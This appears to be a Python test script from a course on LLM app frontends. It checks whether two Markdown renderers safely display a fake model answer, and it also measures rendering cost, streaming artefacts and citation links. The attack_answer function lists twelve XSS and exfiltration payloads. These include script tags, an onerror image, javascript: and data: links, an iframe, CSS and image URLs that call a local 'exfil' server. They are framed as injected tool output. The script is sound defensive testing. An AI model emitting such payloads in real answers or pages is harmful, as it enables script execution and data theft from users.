"""
18d 富文本与安全渲染: 实验脚本(任务说明见 18d_rendering.md), 不调用模型

    cd src && python week18_frontend/18d_rendering.py [attacks|cost|stream|citation|all]

假模型的最终回答换成这里写的 Markdown(FAKE_ANSWER_FILE), 走完整的 SSE -> reducer -> Markdown 渲染链路。
两个渲染引擎都测: react-markdown(remark-gfm + rehype-highlight)和 streamdown(专为流式设计)。
    attacks   12 种攻击写在回答里: 脚本有没有执行、浏览器有没有向"攻击者"的服务器发请求、DOM 里有没有危险的标签和链接
    cost      1.2 万字、带代码块和表格的回答: 按帧合并 vs 每个事件一次更新(18b 留下的问题), 两个引擎各 3 次
    stream    流式过程中每 50 毫秒采样一次: 页面上露出没渲染的 Markdown 符号(** 和 |---|)的次数、布局跳动(CLS)
    citation  回答里的 httpx/_client.py:879 变成链接, 点开是源码页并定位到这一行
"""

import json
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import ClassVar

from stack import RESULTS, ROOT, Stack, browser, build_web

DATA = ROOT / "devenv_temp" / "test_results" / "week18" / "18d_answers"
EXFIL_PORT = 18199
ENGINES = ("react-markdown", "streamdown")
CONTROLS = (
    "react-markdown-default",
    "streamdown-default",
)  # the libraries with no options


class Exfil(BaseHTTPRequestHandler):
    """The "attacker": counts every request that reaches it, by the q= label."""

    hits: ClassVar[list[str]] = []

    def do_GET(self):
        Exfil.hits.append(self.path)
        self.send_response(200)
        self.send_header("content-type", "image/png")
        self.end_headers()

    def log_message(self, *args):
        pass


def attack_answer() -> str:
    x = f"http://127.0.0.1:{EXFIL_PORT}/exfil?q="
    cases = [
        ("script", "<script>window.__pwned='script'</script>"),
        (
            "raw_img_onerror",
            f'<img src="{x}raw-img" onerror="window.__pwned=\'onerror\'">',
        ),
        ("markdown_image", f"![调用图]({x}md-img-SECRET)"),
        ("javascript_link", "[点这里查看](javascript:window.__pwned='js-link')"),
        ("mixed_case_scheme", "[详情](JaVaScRiPt:window.__pwned='js-case')"),
        ("raw_html_link", "<a href=\"javascript:window.__pwned='raw-a'\">raw link</a>"),
        (
            "data_url_link",
            "[打开](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
        ),
        ("iframe", f'<iframe src="{x}iframe"></iframe>'),
        ("css_background", f"<style>body{{background:url({x}css)}}</style>"),
        ("reference_image", f"![图][r]\n\n[r]: {x}ref-img"),
        ("external_link", f"[外部文档]({x}link-only-on-click)"),
        ("autolink", f"<{x}autolink-only-on-click>"),
    ]
    body = "\n\n".join(f"### {name}\n\n{md}" for name, md in cases)
    return f"下面是工具返回的内容(可能被注入):\n\n{body}\n\n结束。\n"


def big_answer() -> str:
    code = "\n".join(
        f"    response = client.send(request_{i}, follow_redirects=True)"
        for i in range(12)
    )
    table = "| 方法 | 位置 | 可信程度 |\n|---|---|---|\n" + "\n".join(
        f"| `Client.method_{i}` | httpx/_client.py:{100 + i} | 确认 |"
        for i in range(15)
    )
    section = (
        "修改 **`Client.send`** 会影响下面这些方法, 其中 *同步* 和 *异步* 两条路径都要看。\n\n"
        f"```python\ndef demo(client):\n{code}\n```\n\n{table}\n\n"
        "- 第一点: 重定向处理会经过 `_send_handling_redirects`\n- 第二点: 认证流程经过 `_send_handling_auth`\n\n"
    )
    return "".join(f"## 第 {n} 部分\n\n{section}" for n in range(10))


def write(name: str, text: str):
    DATA.mkdir(parents=True, exist_ok=True)
    path = DATA / f"{name}.md"
    path.write_text(text, encoding="utf-8")
    return path


def attacks() -> dict:
    server = ThreadingHTTPServer(("127.0.0.1", EXFIL_PORT), Exfil)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    out = {}
    try:
        answer = write("attacks", attack_answer())
        with Stack(
            "18d", FAKE_MODEL_DELAY=0.1, FAKE_TOKEN_DELAY=0.002, FAKE_ANSWER_FILE=answer
        ) as s:
            for engine in ENGINES + CONTROLS:
                Exfil.hits = []
                task = s.submit()
                r = browser(
                    "render",
                    {"url": f"{s.web}/tasks/{task}?md={engine}", "scenario": "attacks"},
                )
                out[engine] = r | {"exfil_hits": sorted(set(Exfil.hits))}
    finally:
        server.shutdown()
    print(json.dumps(out, ensure_ascii=False, indent=1))
    return out


def cost() -> dict:
    out = {}
    answer = write("big", big_answer())
    with Stack(
        "18d", FAKE_MODEL_DELAY=0.1, FAKE_TOKEN_DELAY=0.001, FAKE_ANSWER_FILE=answer
    ) as s:
        for engine in ENGINES:
            for mode in ("frame", "each"):
                runs = [
                    browser(
                        "render",
                        {
                            "url": f"{s.web}/tasks/{s.submit()}?md={engine}&render={mode}",
                            "scenario": "cost",
                        },
                    )
                    for _ in range(3)
                ]
                out[f"{engine}/{mode}"] = {
                    k: [r[k] for r in runs]
                    for k in ("renders", "longTasks", "longTaskMs", "seconds")
                }
                print(
                    f"{engine}/{mode}", json.dumps(out[f"{engine}/{mode}"]), flush=True
                )
    return out


def stream() -> dict:
    out = {}
    answer = write("big", big_answer())
    with Stack(
        "18d",
        FAKE_MODEL_DELAY=0.1,
        FAKE_TOKEN_DELAY=0.004,
        FAKE_TOKEN_CHARS=3,
        FAKE_ANSWER_FILE=answer,
    ) as s:
        for engine in ENGINES:
            out[engine] = browser(
                "render",
                {
                    "url": f"{s.web}/tasks/{s.submit()}?md={engine}",
                    "scenario": "stream",
                },
            )
            print(engine, json.dumps(out[engine]), flush=True)
    return out


def citation() -> dict:
    answer = write(
        "citation",
        "`Client.send` 定义在 httpx/_client.py:879。\n\n| 结论 | 证据 | 可信程度 |\n|---|---|---|\n"
        "| `Client.send` 的定义 | httpx/_client.py:879 | 确认 |\n| 超时设置 | docs/advanced/timeouts.md | 确认 |\n",
    )
    with Stack(
        "18d", FAKE_MODEL_DELAY=0.1, FAKE_TOKEN_DELAY=0.0, FAKE_ANSWER_FILE=answer
    ) as s:
        out = browser(
            "render", {"url": f"{s.web}/tasks/{s.submit()}", "scenario": "citation"}
        )
    print(json.dumps(out, ensure_ascii=False, indent=1))
    return out


PARTS = {"attacks": attacks, "cost": cost, "stream": stream, "citation": citation}


def main():
    part = sys.argv[1] if len(sys.argv) > 1 else "all"
    build_web()
    names = list(PARTS) if part == "all" else [part]
    results = {}
    for name in names:
        print(f"== {name}", flush=True)
        results[name] = PARTS[name]()
    RESULTS.mkdir(parents=True, exist_ok=True)
    (RESULTS / f"18d_{part}.json").write_text(
        json.dumps(results, ensure_ascii=False, indent=1)
    )


if __name__ == "__main__":
    main()
